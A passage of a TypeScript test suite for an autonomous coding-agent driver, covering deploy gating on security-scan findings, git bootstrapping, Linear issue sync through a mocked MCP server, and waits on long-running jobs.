    expect(deployRuns(w).filter(r => r.includes('deploy.sh'))).toEqual([])
    expect(w.files.get(GOALS) ?? '').toContain('the scan `scan-tool` exited 1 and printed 2 line(s) it did not print before the run')
    expect(w.files.get(GOALS) ?? '').toContain('Possible SQL injection')
    w.scanHead = { code: 0, out: '' }
    await w.clock.advance(TICK)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(deployRuns(w)).toContain('bash -lc bash scripts/deploy.sh')
  })

  test('a scan whose output was already there where the run started is told, not blocking; output the run adds still blocks (intrect-platform 2026-11-17)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.scanHead = { code: 1, out: 'B105 mon.py:193 hardcoded password\n' }
    // The old finding sat 13 lines higher: a moved line number is the same finding.
    w.scanBase = { code: 1, out: 'B105 mon.py:180 hardcoded password\n' }
    await planned($, w, PLAN_DEPLOY.replace('Scan: none (a test fixture)', 'Scan: scan-tool'))
    await meet($, w)
    await w.clock.advance(TICK)
    // The commit the run started from is scanned once.
    const baseScans = () => w.runs.filter(r => r.includes('worktree add --detach /repo/worktrees/auto-scan-base tip-of-origin/main')).length
    expect(baseScans()).toBe(1)
    expect(deployRuns(w)).toContain('bash -lc bash scripts/deploy.sh')
    expect(w.notifies.some(n => n.includes('with only output from before the run') && n.includes('does not block'))).toBe(true)
    // The next merge brings a finding of its own: that one blocks; the old one is known without a new scan.
    w.scanHead = { code: 1, out: 'B105 mon.py:193 hardcoded password\nB602 decode.py:323 shell=True\n' }
    const deploys = deployRuns(w).length
    await meet($, w)
    await w.clock.advance(TICK)
    expect(deployRuns(w)).toHaveLength(deploys)
    expect(baseScans()).toBe(1)
    expect(w.files.get(GOALS) ?? '').toContain('printed 1 line(s) it did not print before the run (the last deploy the scan passed): B# decode.py:#')
  })

  test('a scan that cannot be told from before the run (the start commit cannot be scanned) blocks', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.scanHead = { code: 1, out: 'B602 a.py:1\n' }
    w.scanBase = { code: -1, out: '' }
    await planned($, w, PLAN_DEPLOY.replace('Scan: none (a test fixture)', 'Scan: scan-tool'))
    await meet($, w)
    await w.clock.advance(TICK)
    expect(deployRuns(w).filter(r => r.includes('deploy.sh'))).toEqual([])
    expect(w.files.get(GOALS) ?? '').toContain('could not be scanned to tell output from before the run apart')
  })

  test('a broken deploy file keeps the run from starting', async ($, on) => {
    const w = world(on)
    w.files.set('/repo/.claude/auto-deploy.json', '{"codeql": "python"}')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start')).text).toContain('Not started: .claude/auto-deploy.json needs a "command" string')
  })
})

describe('a directory with no git repository', () => {
  test('start runs git init, ignores secrets, makes the first commit, and lands milestones in main itself', async ($, on) => {
    const w = world(on)
    w.repo = false
    w.origin = false
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    const text = (await cmd($, 'start build a tiny lib')).text ?? ''
    expect(text).toContain('auto-claude on in /repo')
    expect(text).toContain('Initialized a git repository')
    expect(text).toContain('No remote: milestones land in main')
    expect(w.runs.some(a => a.includes(' init -b main'))).toBe(true)
    expect(w.runs.some(a => a.includes('commit --allow-empty -m Initial commit'))).toBe(true)
    expect(w.runs.some(a => a.includes('config receive.denyCurrentBranch updateInstead'))).toBe(true)
    expect(w.files.get('/repo/.gitignore')).toMatch(/\.env[\s\S]*worktrees\//)
    await w.clock.advance(200)
    expect(w.prompts[0]).toContain('This repository has no remote')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    // The loop builds from the local branch, with no remote to fetch.
    expect(w.adds[0]).toBe(`git -C /repo worktree add ${WT1} -b ${BR1} main`)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.pushes.some(a => a.endsWith(' push . HEAD:main'))).toBe(true)
    expect(w.runs.some(a => a.includes(' fetch '))).toBe(false)
    expect(w.runs.some(a => a.includes('rebase main'))).toBe(true)
  })

  test('the home directory is not bootstrapped', async ($, on) => {
    const w = world(on)
    w.repo = false
    w.cwd = '/home'
    await $.session.start({ cwd: '/home', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start')).text).toContain('Not a project directory')
    expect(w.runs.some(a => a.includes(' init'))).toBe(false)
  })
})

describe('Linear sync', () => {
  // A fake Linear behind $.mcp.call: issues, comments and every write.
  function linear(on: On, w: W) {
    const l = {
      issues: [{ id: 'KT-1', title: 'add() is wrong', updatedAt: '2026-11-13T10:00:00Z', status: 'Todo', statusType: 'unstarted' }] as Array<Record<string, string>>,
      comments: {} as Record<string, Array<{ body: string; createdAt: string }>>,
      writes: [] as string[],
      // Like Linear on 2026-11-22 (AGT-4926): a comment moves the issue's updatedAt (1.20.1).
      commentMoves: false,
      commentN: 0,
    }
    w.files.set('/home/.claude/linear.json', JSON.stringify({ repo_mapping: { repo: { team: 'T', projectName: 'Repo' } } }))
    const text = (v: unknown) => ({ value: { content: [{ type: 'text' as const, text: JSON.stringify(v) }], isError: false } })
    on('mcp.call', (_, e) => {
      const a = e.args
      // Linear's tools since 2026-12-22: ListIssues with a view and a filter, the writes by UUID.
      const uid = (id: unknown) => `uid-${String(id)}`
      if (e.tool === 'SearchEntities') return text({ results: [{ id: 'proj-repo', type: 'Project', name: 'Repo' }] })
      if (e.tool === 'ListIssues') {
        const types = (a.filter as { statusType?: { $is?: string[] } } | undefined)?.statusType?.$is ?? []
        return text({ issues: l.issues.filter(i => types.includes(i.statusType!)).map(i => ({ ...i, identifier: i.id, id: uid(i.id) })), page: { hasMore: false } })
      }
      if (e.tool === 'RetrieveEntities') {
        const id = String((a.entities as Array<{ id: string }>)[0]!.id)
        const found = l.issues.find(i => i.id === id)
        if (found === undefined) return text({ entities: [] })
        const wantComments = (a.selectByType as { Issue?: { comments?: unknown } } | undefined)?.Issue?.comments !== undefined
        return text({ entities: [{ ...found, identifier: found.id, id: uid(found.id), ...(wantComments ? { comments: { items: l.comments[id] ?? [] } } : {}) }] })
      }
      if (e.tool === 'UpdateIssue') {
        const id = String((a.issue as { id: string }).id).replace(/^uid-/, '')
        const state = String((a.state as { type: string }).type)
        l.writes.push(`state ${id} ${state}`)
        const issue = l.issues.find(i => i.id === id)
        // A write moves updatedAt, as Linear does.
        // Never backwards, as in Linear: a comment may have moved it later already.
        if (issue !== undefined) Object.assign(issue, { updatedAt: issue.updatedAt > '2026-11-13T11:00:00Z' ? issue.updatedAt : '2026-11-13T11:00:00Z', statusType: state === 'completed' ? 'completed' : 'started' })
        return text(issue ?? {})
      }
      if (e.tool === 'PostComment') {
        const id = String((a.target as { id: string }).id).replace(/^uid-/, '')
        l.writes.push(`comment ${id} ${String(a.body)}`)
        const moved = l.commentMoves ? l.issues.find(i => i.id === id) : undefined
        if (moved !== undefined) moved.updatedAt = `2026-11-13T15:00:${String(l.commentN++).padStart(2, '0')}Z`
        ;(l.comments[id] ??= []).push({ body: String(a.body), createdAt: '2026-11-13T11:00:00Z' })
        return text({ id: 'c' })
      }
      return { value: { content: [{ type: 'text' as const, text: 'unknown tool' }], isError: true } }
    })
    return l
  }

  test('the planning prompt lists open issues; a milestone naming one moves it to started, and its merge to Done with evidence', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    expect(w.prompts[0]).toContain('Linear project "Repo" has 1 open issue(s)')
    expect(w.prompts[0]).toContain('KT-1 [Todo] add() is wrong')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()'))
    await ready($)
    await w.clock.advance(1_200)
    await w.clock.advance(TICK)
    expect(l.writes).toContain('state KT-1 started')

    await meet($, w)
    await w.clock.advance(TICK)
    expect(l.writes).toContain('state KT-1 completed')
    expect(l.writes.find(x => x.startsWith('comment KT-1'))).toContain('[auto-claude] Merged into main')
    expect((await cmd($, 'status')).text).toContain('linear: project Repo')
  })

  // ---- 1.17.4: Done only on the last line naming the issue; no person comment on an app-owned issue

  async function plannedWith($: Engine, w: W, queue: string) {
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, queue)
    await ready($)
    await w.clock.advance(1_200)
  }

  test('last line: two lines naming one issue keep it open after the first lands; only the second moves it to Done', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()').replace('- [ ] sub()', '- [ ] [KT-1] sub()'))
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.files.get(GOALS)).toMatch(/- \[x\] \[KT-1\] add\(\)/)
    expect(l.writes).not.toContain('state KT-1 completed')
    expect(l.writes.find(x => x.startsWith('comment KT-1'))).toContain('1 more milestone(s) naming this issue are still open')
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(l.writes.filter(x => x === 'state KT-1 completed')).toHaveLength(1)
    expect(l.writes.filter(x => x.startsWith('comment KT-1')).at(-1)).toContain('Moved to Done by auto-claude')
  })

  test('merge comment is not a change: the first of two lines naming an issue lands while the second is built, its comment moves updatedAt; the second still moves it to Done, with no follow-up (1.20.2)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    l.commentMoves = true
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()').replace('- [ ] sub()', '- [ ] [KT-1] sub()'))
    // Milestone 1 waits on CI; milestone 2 starts stacked (its start restamps KT-1 at 11:00).
    await meet($, w)
    expect(w.adds).toHaveLength(2)
    // Milestone 1 lands: its "still open" comment moves updatedAt to 15:00.
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(10_000)
    expect(w.merged).toHaveLength(1)
    expect(l.writes.find(x => x.startsWith('comment KT-1'))).toContain('1 more milestone(s) naming this issue are still open')
    expect(l.issues.find(i => i.id === 'KT-1')!.updatedAt).toBe('2026-11-13T15:00:00Z')
    // Milestone 2 lands: nothing a person did, so KT-1 moves to Done.
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(2)
    expect(l.writes.some(x => x.includes('changed in Linear while this was built'))).toBe(false)
    expect(l.writes.filter(x => x === 'state KT-1 completed')).toHaveLength(1)
    expect(l.writes.filter(x => x.startsWith('comment KT-1')).at(-1)).toContain('Moved to Done by auto-claude')
    expect(parseQueue(w.files.get(GOALS) ?? '').filter(i => i.condition.includes('comments and changes on KT-1'))).toEqual([])
  })

  test('last line: an issue that is a mapped agent session gets no comment under the person, and still moves to Done', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    w.files.set('/home/.claude/linear.json', JSON.stringify({ repo_mapping: { repo: { team: 'T', projectId: 'proj-1', projectName: 'Repo' } } }))
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.events.push({ id: 1, action: 'created', sessionId: 'sess-1', projectId: 'proj-1', identifier: 'KT-1', title: 'add() is wrong' })
    // The other line names another issue, so KT-1 is not split into sub-issues.
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()').replace('- [ ] sub()', '- [ ] [KT-9] sub()'))
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(l.writes).toContain('state KT-1 completed')
    expect(l.writes.filter(x => x.startsWith('comment KT-1'))).toEqual([])
    // The evidence went to the session as the app's response, with the PR.
    expect(w.agent.calls.some(c => c.method === 'POST' && c.path === '/v1/activity' && c.body.sessionId === 'sess-1' && c.body.content.type === 'response')).toBe(true)
  })

  test('held app issue gets no person comment: a deferred milestone naming a mapped session issue makes no save_comment; another issue still does (1.19.3)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    l.issues.push({ id: 'KT-9', title: 'sub() is wrong', updatedAt: '2026-11-13T10:00:00Z', status: 'Todo', statusType: 'unstarted' })
    w.files.set('/home/.claude/linear.json', JSON.stringify({ repo_mapping: { repo: { team: 'T', projectId: 'proj-1', projectName: 'Repo' } } }))
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.events.push({ id: 1, action: 'created', sessionId: 'sess-1', projectId: 'proj-1', identifier: 'KT-1', title: 'add() is wrong' })
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()').replace('- [ ] sub()', '- [ ] [KT-9] sub()'))
    await w.clock.advance(TICK)
    const defer = (reason: string) => $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason, category: 'human-decision', persons_rule: 'ask me first' } as never)
    // The app-owned issue: deferred, told in its session, no comment as the person.
    expect((await defer('needs a decision on rounding')).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(TICK)
    expect(l.writes.filter(x => x.startsWith('comment KT-1'))).toEqual([])
    expect(w.agent.calls.some(c => c.method === 'POST' && c.path === '/v1/activity' && c.body.sessionId === 'sess-1' && c.body.content.type === 'elicitation')).toBe(true)
    // A non-session issue still gets the held comment.
    expect((await defer('needs a decision on sign')).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(TICK)
    expect(l.writes.filter(x => x.startsWith('comment KT-9')).at(-1)).toContain('was held')
  })

  test('held comment is not a change: a deferred milestone on a person-owned issue queues no follow-up from its own comment, even when the comment moves updatedAt; a person\'s later comment still does (1.20.1)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    l.commentMoves = true
    l.issues.push({ id: 'KT-9', title: 'sub() is wrong', updatedAt: '2026-11-13T10:00:00Z', status: 'Todo', statusType: 'unstarted' })
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-9] add()'))
    await w.clock.advance(TICK)
    expect((await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs a decision on rounding', category: 'human-decision', persons_rule: 'ask me first' } as never)).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(TICK)
    expect(l.writes.filter(x => x.startsWith('comment KT-9')).at(-1)).toContain('was held')
    expect(l.issues.find(i => i.id === 'KT-9')!.updatedAt).toBe('2026-11-13T15:00:00Z')
    const followUps = () => parseQueue(w.files.get(GOALS) ?? '').filter(i => i.condition.startsWith('[KT-9]') && i.condition.includes('comments and changes'))
    // The next sync (every 10 min) reads KT-9, whose updatedAt the held comment moved: no follow-up.
    await w.clock.advance(11 * MIN)
    expect(l.writes.filter(x => x.startsWith('comment KT-9'))).toHaveLength(1)
    expect(followUps()).toEqual([])
    // A person's comment after it is still a change (before the run's other milestone ends it).
    l.comments['KT-9'] = [...(l.comments['KT-9'] ?? []), { body: 'please handle negatives too', createdAt: '2026-11-13T20:00:00Z' }]
    await w.clock.advance(10 * MIN)
    expect(followUps()).toHaveLength(1)
  })

  test('last line: a single line naming an issue moves it to Done with the evidence comment, as before', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    await plannedWith($, w, QUEUE.replace('- [ ] add()', '- [ ] [KT-1] add()'))
    await meet($, w)
    await w.clock.advance(TICK)
    expect(l.writes).toContain('state KT-1 completed')
    const c = l.writes.find(x => x.startsWith('comment KT-1')) ?? ''
    expect(c).toContain('Moved to Done by auto-claude')
    expect(c).not.toContain('still open')
  })

  test('an issue opened or commented on mid-run is queued as a milestone; the driver\'s own comments are not changes', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    await planned($, w)
    // A new issue, and a person's comment on the one the plan saw.
    l.issues.push({ id: 'KT-2', title: 'sub() needs docs', updatedAt: '2026-11-13T12:00:00Z', status: 'Todo', statusType: 'unstarted' })
    l.comments['KT-1'] = [{ body: 'also handle floats', createdAt: '2026-11-13T12:30:00Z' }, { body: '[auto-claude] noise', createdAt: '2026-11-13T13:00:00Z' }]
    await w.clock.advance(11 * MIN)
    const queue = w.files.get(GOALS) ?? ''
    expect(queue).toContain('- [ ] [KT-2] sub() needs docs: what Linear KT-2 asks is resolved on this branch')
    expect(queue).toContain('- [ ] [KT-1] add() is wrong: the comments and changes on KT-1 since 2026-11-13T10:00:00Z are handled')
    // The lines parse back to one condition each, with no check.
    expect(parseQueue(queue).filter(i => i.condition.startsWith('[KT-')).every(i => i.check === undefined)).toBe(true)
    // Nothing new: the next sync queues nothing more.
    await w.clock.advance(11 * MIN)
    expect(parseQueue(w.files.get(GOALS) ?? '').filter(i => i.condition.startsWith('[KT-')).length).toBe(2)
  })

  test('a pending line whose issue was closed is blocked, and a closed issue is never moved to started', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const l = linear(on, w)
    l.issues.push({ id: 'KT-3', title: 'sub', updatedAt: '2026-11-13T10:00:00Z', status: 'Todo', statusType: 'unstarted' })
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE.replace('- [ ] sub()', '- [ ] [KT-3] sub()'))
    await ready($)
    await w.clock.advance(1_200)
    // The person cancels KT-3 while milestone 1 is built.
    Object.assign(l.issues[1]!, { statusType: 'canceled', status: 'Canceled' })
    await w.clock.advance(11 * MIN)
    expect(w.files.get(GOALS)).toMatch(/- \[!\] \[KT-3\] sub\(\).*Linear KT-3 was closed \(Canceled\)/)
    expect(l.writes.filter(x => x.startsWith('state KT-3'))).toEqual([])
  })

  test('a run that started without Linear adopts the project on a tick once the repo is mapped', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    linear(on, w)
    const mapping = w.files.get('/home/.claude/linear.json')!
    w.files.delete('/home/.claude/linear.json')
    await planned($, w)
    expect((await cmd($, 'status')).text).toContain('linear: off')
    w.files.set('/home/.claude/linear.json', mapping)
    await w.clock.advance(TICK)
    expect((await cmd($, 'status')).text).toContain('linear: project Repo')
  })

  test('a repository mapped to no project syncs nothing and says so', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    expect((await cmd($, 'status')).text).toContain('linear: off')
  })
})

describe('waits on compute (:: after:, wait_until)', () => {
  const AFTER = 'grep -q "CACHE DONE" /data/cache.log'
  const ALIVE = 'tmux has-session -t cache'
  const WAITQ = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] record the cache :: check: python3 -m unittest -q test_cache :: after: ${AFTER} :: alive: ${ALIVE}\n`
  const finals = (w: W) => w.runs.filter(r => r.includes('worktree add --detach /repo/worktrees/auto-final')).length

  test('only waiting lines left: no final check, no round spent, no stop, no idle nudge; it starts when its after passes (ArtifactNet 2026-11-15)', { timeoutMs: 300_000 }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    // The waiting line is not started first, though it is not first to wait.
    expect(w.adds).toEqual([`git -C /repo worktree add ${WT1} -b ${BR1} origin/main`])
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.pushes.some(p => p.includes('HEAD:main') && p.includes(WT1))).toBe(true)
    // Five hours of a cache build: the run waits, polled every 3 min.
    for (let i = 0; i < 10; i++) await w.clock.advance(30 * MIN)
    expect(finals(w)).toBe(0)
    expect(w.adds).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('idle') || n.includes('stopped') || n.includes('finished'))).toBe(false)
    expect(w.runs.filter(r => r === `bash -lc ${AFTER}`).length).toBeGreaterThan(50)
    const status = (await cmd($, 'status')).text
    expect(status).toContain('auto-claude on · phase run · round 1')
    expect(status).toMatch(/waiting 5\.\d h: record the cache on `grep -q "CACHE DONE"/)
    expect(status).not.toContain('stalled')
    // The cache is done: the next poll starts the line.
    w.cmdExit.set(AFTER, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.notifies.some(n => n.includes('wait over after 5.') && n.includes('record the cache'))).toBe(true)
    expect(w.adds.at(-1)).toBe('git -C /repo worktree add /repo/worktrees/goal-02-record-the-cache -b goal/02-record-the-cache origin/main')
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(finals(w)).toBe(1)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed after 1 round(s). 2 merged, 0 held')
  })

  // 1.90.0: how soon a wait that is over is seen.
  const asks = (w: W, after = AFTER) => w.runs.filter(r => r === `bash -lc ${after}`).length
  async function waiting($: Engine, w: W, queue = WAITQ) {
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, queue)
    await ready($)
    await w.clock.advance(1_200)
  }
  // Moves the clock a second at a time, so commands that take time end on it.
  const run = async (w: W, ms: number) => {
    for (let i = 0; i < ms; i += 1_000) {
      await w.clock.advance(1_000)
      for (const l of w.later.filter(x => x.at <= w.clock.now())) {
        w.later.splice(w.later.indexOf(l), 1)
        l.go()
      }
      for (let k = 0; k < 50; k++) await Promise.resolve()
    }
  }

  test('a condition that is cheap to ask is asked on every tick while nothing is built, and every 3 min while something is (1.90.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    let before = asks(w)
    await turnStart($)
    for (let i = 0; i < 12; i++) await w.clock.advance(TICK)
    expect(asks(w) - before).toBe(2)
    await turnEnd($)
    await meet($, w)
    before = asks(w)
    for (let i = 0; i < 12; i++) await w.clock.advance(TICK)
    expect(asks(w) - before).toBeGreaterThanOrEqual(11)
    w.cmdExit.set(AFTER, 0)
    await w.clock.advance(TICK)
    await w.clock.advance(200)
    expect(w.adds.at(-1)).toContain('goal-02-record-the-cache')
  })

  test('the sign that a job lives is looked at every 3 min as before: two misses in a row are not one minute apart (1.90.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    await meet($, w)
    await w.clock.advance(3 * MIN)
    const before = asks(w, ALIVE)
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(3 * MIN + TICK)
    expect(asks(w, ALIVE) - before).toBe(1)
    expect(w.prompts.some(p => p.includes('looks dead'))).toBe(false)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.prompts.some(p => p.includes('looks dead'))).toBe(true)
  })

  test('a condition that takes 12 s is asked every 2 min beside its poll, and eight of them are asked four at a time beside a cheap one (1.90.0)', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    const slow = Array.from({ length: 8 }, (_, i) => `ssh box test -f done-${i}`)
    for (const s of slow) {
      w.cmdExit.set(s, 1)
      w.cmdTakes.set(s, 12_000)
    }
    await waiting($, w, WAITQ + slow.map((s, i) => `- [ ] slow line ${i} :: check: true :: after: ${s}\n`).join(''))
    await run(w, 30_000)
    await meet($, w)
    await run(w, 4 * 60_000)
    const before = asks(w, slow[0])
    await run(w, 12 * 60_000)
    expect(w.cmdsAtOnce).toBe(4)
    expect(asks(w, slow[0]) - before).toBeGreaterThanOrEqual(5)
    expect(asks(w, slow[0]) - before).toBeLessThanOrEqual(8)
    w.cmdExit.set(AFTER, 0)
    await run(w, 60_000)
    expect(w.adds.at(-1)).toContain('goal-02-record-the-cache')
  })

  test('a session that is opened again looks within seconds, whenever it looked last (1.90.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    await meet($, w)
    await w.clock.advance(2 * TICK)
    w.cmdExit.set(AFTER, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await w.clock.advance(2_500)
    await w.clock.advance(200)
    expect(w.adds.at(-1)).toContain('goal-02-record-the-cache')
  })

  test('the time cap leaves the waiting out: a run that waits 6 h is not stopped at 3 h', { timeoutMs: 300_000, options: { ciPollSec: 120, maxHours: 3 } }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(60 * MIN)
    expect(w.notifies.some(n => n.includes('time cap'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('auto-claude on')
  })

  // 2026-12-31T12:57Z: three healthy lines of a chain were offered as late 2 h in, while the line before them rendered.
  test('a line waiting for an earlier line to land is not late while that line can still bring it; once nothing can, it is asked about', { timeoutMs: 300_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    const LANDS = 'git cat-file -e origin/main:docs/set.json'
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    w.cmdExit.set(LANDS, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] render the set :: check: true :: after: ${AFTER} :: alive: ${ALIVE} :: within: 12h\n- [ ] train on the set :: check: true :: after: ${LANDS}\n`)
    await ready($)
    for (let i = 0; i < 40; i++) await w.clock.advance(10 * MIN)
    expect(w.prompts.some(p => p.includes('A wait looks late'))).toBe(false)
    // The first line is given up on: nothing can land the file now, and 2 h later the model is asked.
    w.files.set(GOALS, w.files.get(GOALS)!.replace('- [ ] render', '- [!] render'))
    for (let i = 0; i < 14; i++) await w.clock.advance(10 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks late'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain('train on the set')
  })

  test('a job that died: alive failing twice asks the model once, with the poll output; once it runs again it may be asked again', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(10 * MIN)
    expect(w.prompts.some(p => p.includes('A wait looks dead'))).toBe(false)
    // Only the wait is left: the status line says how long, and that it is polled.
    expect(w.files.get(PIECE)).toMatch(/^auto·wait \d+m, polled [0-3]m ago·R1·M1\/2$/)
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain(`alive \`${ALIVE}\` exited 1`)
    expect(asked[0]).toContain('Relaunch it if it died')
    expect(w.notifies.some(n => n.includes('a waited-on job looks dead'))).toBe(true)
    await w.clock.advance(30 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks dead'))).toHaveLength(1)
    expect((await cmd($, 'status')).text).toContain('alive failing')
    expect(w.files.get(PIECE)).toMatch(/^!auto·wait \d+m, alive check failing·R1/)
  })

  test('a wait past its within asks the model once; past twice it the line is held and the run goes on', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] record the cache :: check: true :: after: ${AFTER} :: within: 30m\n`)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(36 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks late'))).toHaveLength(1)
    await w.clock.advance(30 * MIN)
    expect(w.files.get(GOALS)).toMatch(/- \[!\] record the cache .*twice its within/)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(finals(w)).toBe(1)
    expect((await cmd($, 'status')).text).toContain('1 merged, 0 held, 1 blocked')
  })

  // The sequence of claude-mod's 2026-12-15T11:14:35Z problem: #124's alive check
  // failed twice, the driver asked the session to look, no milestone was current,
  // and the wait the builder recorded for its relaunched job was refused as only
  // for milestones of a running loop.
  test('a builder handed a waited-on job that died waits for its relaunch: the ask turn re-points the asked line and it keeps waiting on its branch (1.64.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    // As long as this repository's own lines: the ask quotes only the first 160 characters.
    const LONG = 'add() returns a+b for every pair of ints its callers pass, negative ones, zero and the largest a 64-bit int holds included, with no overflow and no float in between'
    const BRL = 'goal/01-add-returns-a-b-for-every-pair'
    const UNTIL = 'test -f /data/m22/final.json'
    const ALIVE1 = 'tmux has-session -t m22'
    const RELAUNCHED = 'test -f /data/m22b/final.json'
    const ALIVE2 = 'tmux has-session -t m22b'
    const PROGRESS2 = 'tail -1 /data/m22b/train.log'
    const line = () => parseQueue(w.files.get(GOALS) ?? '').find(i => i.condition === LONG)!
